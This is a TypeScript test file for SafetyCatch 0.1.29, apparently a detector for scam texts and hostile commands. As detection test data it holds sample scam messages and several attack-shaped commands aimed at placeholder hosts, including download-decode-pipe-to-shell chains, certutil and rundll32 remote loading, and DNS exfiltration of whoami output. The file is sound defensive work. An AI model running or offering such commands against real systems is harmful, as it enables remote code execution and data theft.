// Copyright 2026 The SafetyCatch Authors
// SPDX-License-Identifier: Apache-2.0
//
// 0.1.29, from the audit "SafetyCatch code audit round 2" (2026-12-15). False alarms first:
// - toll brand names alone, safety advice ("we never ask customers to buy gift cards"), government sites;
// - everyday administration: shares on the local network, a certificate decoded with certutil, a printer
//   installed with rundll32, a path in a comment, the machine's own name in a lookup.
// Then two additions: unpack or decode steps between a download and the shell, and Microsoft's short
// device sign-in address. Commands are harmless and put together from pieces; hosts are .test/.example
// or reserved addresses.

import assert from 'node:assert/strict';
import { describe, test } from 'node:test';

import { analyzeAuthFlow, analyzeCommand, analyzeMessage } from '../src/index.ts';

const cmd = (text: string) => analyzeCommand(text);
const cmdIds = (text: string): string[] => cmd(text).findings.map((f) => f.ruleId);
const msg = (text: string) => analyzeMessage(text, { channel: 'sms' });
const msgIds = (text: string): string[] => msg(text).findings.map((f) => f.ruleId);
const B = String.fromCharCode(92);
const UNC = B + B;
const GET = ['cu', 'rl'].join('');
const SITE = 'https://example.test';
const pipe = (...steps: string[]): string => steps.join(' | ');

describe('0.1.29 messages: honest texts stay quiet', () => {
  test('a toll brand name alone, and "good to go", are not a toll scam', () => {
    for (const text of ['Good to go for tomorrow, see you at 9!', 'Remember to add money to the SunPass before the trip', 'Take the toll roads, it is faster', 'I-Pass lane is on the left']) {
      assert.equal(msg(text).level, 'safe', text);
    }
  });
  test('a toll brand next to a debt still counts, in either order', () => {
    assert.ok(msgIds('SunPass: your account has an outstanding balance. Pay today to avoid late fees.').includes('msg.toll'));
    assert.ok(msgIds('Final notice: you owe $6.99 on your E-ZPass account.').includes('msg.toll'));
    const v = msg('E-ZPass final reminder: you have an outstanding toll balance. Pay now at https://ezpass-toll-pay.top/x');
    assert.ok(['high', 'critical'].includes(v.level), v.level);
  });
  test('safety advice is not the scam it describes', () => {
    for (const text of [
      'Security tip from your bank: we never ask customers to buy gift cards or to move money to a safe account.',
      'Warning: fraudsters may ask you to install AnyDesk or TeamViewer. We will never do that.',
      'If someone asks you to pay with gift cards, it is a scam. Hang up.',
    ]) {
      assert.equal(msg(text).level, 'safe', text);
    }
  });
  test('the instruction itself is still caught, also right after a sentence that says "do not"', () => {
    assert.ok(msgIds('Do not tell anyone. Buy three gift cards and send me the codes.').includes('msg.gift-card'));
    assert.ok(msgIds('Please install AnyDesk so our agent can fix your refund.').includes('msg.remote-access'));
    assert.ok(msgIds('To keep your savings protected, transfer your money to a safe account today.').includes('msg.safe-account'));
  });
  test('a link to a government site is not a link to an unrecognised site', () => {
    const story = (url: string): string => `Final reminder: you have an unpaid toll balance of $6.99. Pay now to avoid a late fee: ${url}`;
    const fake = msg(story('https://nyc-gov-fines.example.top/pay'));
    assert.ok(['high', 'critical'].includes(fake.level), fake.level);
    for (const url of ['https://www.nyc.gov/finance', 'https://www.gov.uk/pay-parking-fine', 'https://www.amendes.gouv.fr/']) {
      const real = msg(story(url));
      assert.ok(real.score < fake.score && !['high', 'critical'].includes(real.level), `${url}: ${real.level} ${real.score}`);
    }
    // a look-alike that only starts like a government name is judged as before
    assert.ok(['high', 'critical'].includes(msg('IRS notice: claim your refund now at https://irs.gov-refund-claims.top/claim').level));
  });
});

describe('0.1.29 commands: everyday administration stays quiet', () => {
  test('shares on the local network, by name or private address', () => {
    for (const text of [`net use Z: ${UNC}fileserver${B}share`, `pushd ${UNC}nas${B}media`, `robocopy ${UNC}192.168.1.20${B}backup D:${B}backup /MIR`, `msiexec /i ${UNC}fileserver${B}apps${B}tool.msi`, `xcopy ${UNC}10.0.0.5${B}public${B}docs C:${B}docs /E`]) {
      assert.equal(cmd(text).level, 'safe', text);
    }
  });
  test('a share on a public address, a WebDAV marker and "net use" with a web address still count', () => {
    assert.ok(cmdIds(`start ${UNC}203.0.113.5${B}share${B}a.lnk`).includes('cmd.unc-webdav'));
    assert.ok(cmdIds(`dir ${UNC}192.168.1.20@8080${B}share${B}`).includes('cmd.unc-webdav'));
    assert.ok(cmdIds(`dir ${UNC}files.example.test@ssl${B}docs${B}`).includes('cmd.unc-webdav'));
    assert.ok(cmdIds(`net use Z: ${SITE}/dav`).includes('cmd.unc-webdav'));
    assert.ok(cmdIds(`msiexec /i ${SITE}/tool.msi /qn`).includes('cmd.lolbin.msiexec-remote'));
    assert.ok(cmdIds(`msiexec /i ${UNC}files.example.test${B}apps${B}tool.msi /qn`).includes('cmd.lolbin.msiexec-remote'));
  });
  test('certutil decoding a certificate, a printer install, the own host name in a lookup, a path in a comment', () => {
    for (const text of ['certutil -decode cert.b64 cert.cer', `rundll32 printui.dll,PrintUIEntry /in /n ${UNC}printserver${B}HP-Floor2`, 'ping $(hostname).corp.example.com', `Get-Process | Export-Csv out.csv # C:${B}Reports${B}out.csv`, `# C:${B}Users${B}me${B}Documents${B}budget.xlsx`]) {
      assert.equal(cmd(text).level, 'safe', text);
    }
  });
  test('the attack shapes behind those rules still count', () => {
    assert.ok(cmdIds(`certutil -decode a.txt %TEMP%${B}a.exe`).includes('cmd.lolbin.certutil'));
    assert.ok(cmdIds(`certutil -urlcache -f ${SITE}/a.txt a.txt`).includes('cmd.lolbin.certutil'));
    assert.ok(cmdIds('nslookup $(whoami | base64).x.example.test').includes('cmd.dns-exfil'));
    assert.ok(cmdIds(`rundll32 ${UNC}files.example.test${B}a${B}b.dll,Start`).includes('cmd.lolbin.rundll32'));
    const padded = `powershell -c "Get-Date"${' '.repeat(60)}# C:${B}Company${B}Internal${B}HRPolicy.docx`;
    assert.ok(cmdIds(padded).includes('cmd.fake-path-comment'));
  });
});

describe('0.1.29 additions', () => {
  test('unpack or decode steps between a download and the shell', () => {
    for (const text of [
      pipe(`${GET} -fsSL ${SITE}/a.gz`, 'gunzip', 'bash'),
      pipe(`${GET} -s ${SITE}/a.txt`, 'base64 -d', 'sh'),
      pipe(`${GET} -s ${SITE}/a`, "tr 'A-Za-z' 'N-ZA-Mn-za-m'", 'zsh'),
      pipe(`wget -qO- ${SITE}/a`, 'xxd -r -p', 'gunzip', 'sudo bash'),
    ]) {
      assert.ok(cmdIds(text).includes('cmd.unix.pipe-to-shell'), text);
    }
    for (const text of [pipe(`${GET} -s ${SITE}/data.json.gz`, 'gunzip', 'jq .'), pipe(`${GET} -sL ${SITE}/release.tar.gz`, 'tar xz'), pipe(`${GET} -s ${SITE}/list.txt`, 'sed s/a/b/', 'sort', 'uniq')]) {
      assert.equal(cmdIds(text).includes('cmd.unix.pipe-to-shell'), false, text);
    }
  });
  test("Microsoft's short device sign-in address is a device-code page", () => {
    for (const url of ['https://login.microsoft.com/device', 'https://login.microsoftonline.com/device']) assert.equal(analyzeAuthFlow(url).meta?.['flow'], 'device-code', url);
    assert.notEqual(analyzeAuthFlow('https://login.microsoft.com/devices-help').meta?.['flow'], 'device-code');
  });
});
